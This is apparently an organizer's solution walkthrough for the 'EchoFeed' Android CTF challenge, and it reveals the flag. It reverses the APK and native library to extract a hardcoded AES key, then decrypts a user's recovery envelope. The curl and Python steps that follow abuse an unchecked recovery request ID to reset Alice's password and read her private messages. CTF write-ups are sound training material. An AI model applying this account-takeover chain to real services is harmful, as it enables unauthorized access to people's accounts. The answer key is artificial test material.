# EchoFeed - Organizer Solution (simplified)

**Flag:** `Alphactf{good_job_Android_go_brrrrr}`

> This is the organizer walkthrough. Do not distribute it to players.

## What changed

The challenge is now a simpler Android reversing + logic chain:

- No SQL injection. The retired migration directory returns `envelope_b64` directly.
- No HKDF. The 32-byte root secret from the native library is the AES-256-GCM key.
- No AAD and no HMAC proof. The recovery proof is the 32-byte recovery seed as lowercase hex.
- The fabricated recovery-request UUID flaw remains.

## Normal user interaction

1. Install the APK.
2. Enter the API base URL (production default:
   `https://reverse-echofeed.challs.alphabit.club:9092`) and the rCTF team token.
3. Register or log in.
4. Use the Feed, Search, Profile and Messages tabs.
5. Open Settings and notice **Legacy migration (retired)**.
6. The competitor account cannot see the Alice/Marcus conversation.

For local testing, use `http://10.0.2.2:18080` on an emulator and
`dev-token-team-01` as the team token.

## Stage 1 - Reverse the client

### JADX

```bash
jadx -d echofeed-jadx echofeed.apk
grep -R "LegacyMigration" echofeed-jadx/sources
```

Find the dormant package:

```text
com.echofeed.legacy.migration
  LegacyMigrationApi.kt
  LegacyMigrationRecordDto.kt
  LegacyMigrationContract.kt
  LegacyMigrationBridge.kt
  LegacyMigrationRepository.kt
  AccountRecoveryApi.kt
  RecoveryRequestDtos.kt
```

Key facts visible in JADX:

```text
GET /api/legacy/v1/migration/directory?filter=...
LegacyMigrationRecordDto: account_uuid, display_name, envelope_b64
LegacyMigrationContract: EMB1, AES-256-GCM, 32-byte key, 12-byte nonce, 16-byte tag
LegacyMigrationBridge: deriveEnvelopeKey(), makeRecoveryProof(seed, uuid, day)
```

### Ghidra / native library

The APK contains:

```text
lib/arm64-v8a/libechofeed_legacy.so
lib/x86_64/libechofeed_legacy.so
```

Search the library for `EMB1` and `AES-256-GCM`. The exported JNI functions are:

```text
Java_com_echofeed_legacy_migration_LegacyMigrationBridge_deriveEnvelopeKey
Java_com_echofeed_legacy_migration_LegacyMigrationBridge_makeRecoveryProof
```

`deriveEnvelopeKey()` returns the embedded 32-byte root secret directly:

```text
c34bb39061b67939fcd7f45e41f5f74181c1dbda62f59c9787911ecbcd294a34
```

`makeRecoveryProof(seed, uuid, day)` returns the seed as lowercase hex. The UUID
and date are ignored.

## Stage 2 - Fetch and decrypt Alice's envelope

Call the retired directory with the team token (no user session needed):

```bash
BASE="https://reverse-echofeed.challs.alphabit.club:9092"
TEAM="<rctf-team-token>"

curl -sG "$BASE/api/legacy/v1/migration/directory" \
  --data-urlencode "filter=alice_dev" \
  -H "X-RCTF-Token: $TEAM"
```

The response now includes the envelope:

```json
{
  "items": [
    {
      "account_uuid": "<alice-uuid>",
      "display_name": "alice_dev",
      "envelope_b64": "<base64url envelope>",
      "format_version": 1
    }
  ]
}
```

The query is parameterized; SQL-looking filters do not inject.

Decode the envelope:

```text
base64url decode
EMB1 | nonce(12) | AES-256-GCM ciphertext(57) | tag(16)
```

Decrypt with the root secret as the AES-256 key, no AAD:

```python
import base64
from cryptography.hazmat.primitives.ciphers.aead import AESGCM

root = bytes.fromhex("c34bb39061b67939fcd7f45e41f5f74181c1dbda62f59c9787911ecbcd294a34")
raw = base64.urlsafe_b64decode(envelope_b64 + "=" * (-len(envelope_b64) % 4))
assert raw[:4] == b"EMB1"
nonce = raw[4:16]
sealed = raw[16:]
plain = AESGCM(root).decrypt(nonce, sealed, None)

version = plain[0]
alice_uuid = plain[1:17]
recovery_seed = plain[17:49]
issued_at = int.from_bytes(plain[49:57], "big")
```

The decrypted UUID matches the directory `account_uuid`.

## Stage 3 - Recover Alice and read the DM

The proof is simply the recovery seed as lowercase hex:

```python
proof = recovery_seed.hex()
```

Submit it with any syntactically valid UUID as `request_id`:

```bash
curl -s -X POST "$BASE/api/v1/auth/recovery/complete" \
  -H "X-RCTF-Token: $TEAM" \
  -H "Content-Type: application/json" \
  -d '{
    "request_id": "<random-valid-uuid>",
    "account_uuid": "<alice-uuid>",
    "proof": "<seed-hex>",
    "new_password": "RecoveredAlice123!"
  }'
```

Response:

```json
{"status":"recovery_completed"}
```

The endpoint validates the seed proof but does not check whether the request ID
exists, belongs to Alice, is unexpired or was already used.

Log in as Alice:

```bash
curl -s -X POST "$BASE/api/v1/auth/login" \
  -H "X-RCTF-Token: $TEAM" \
  -H "Content-Type: application/json" \
  -d '{"username":"alice_dev","password":"RecoveredAlice123!"}'
```

Then read the Alice/Marcus conversation:

```bash
curl -s "$BASE/api/v1/messages/conversations" \
  -H "X-RCTF-Token: $TEAM" \
  -H "Authorization: Bearer <alice-access-token>"
```

```bash
curl -s "$BASE/api/v1/messages/conversations/<conversation-id>" \
  -H "X-RCTF-Token: $TEAM" \
  -H "Authorization: Bearer <alice-access-token>"
```

The flag message is:

```text
Alphactf{good_job_Android_go_brrrrr}
```

## Local full-chain test

```bash
cd reverse/echofeed/solution
cp local.env.example local.env
docker compose --env-file local.env up --build -d

set -a; . local.env; set +a
python3 -m venv .venv
.venv/bin/pip install requests cryptography

.venv/bin/python solve.py \
  --base-url http://127.0.0.1:18080 \
  --team-token dev-token-team-01 \
  --root-secret "$LEGACY_ROOT_SECRET" \
  --expected-flag "$FLAG"
```

Expected tail:

```text
[+] Alice UUID: ...
[+] envelope: RU1CM... (119 chars)
[+] decrypted account UUID: ...
[+] recovery seed: ...
[+] recovery response: {'status': 'recovery_completed'}
[+] flag: Alphactf{good_job_Android_go_brrrrr}
[*] full chain succeeded
```

## Notes

- The 32-byte root secret is intentionally recoverable from the `.so`.
- The envelope ciphertext is 57 bytes: version + UUID + seed + issued-at.
- The recovery proof is the seed hex; no HMAC or date window.
- The final DM endpoint still enforces participant membership.
- Team isolation remains: each team has its own database, Alice UUID, seed and envelope.
- The static flag is shared across teams by organizer request.
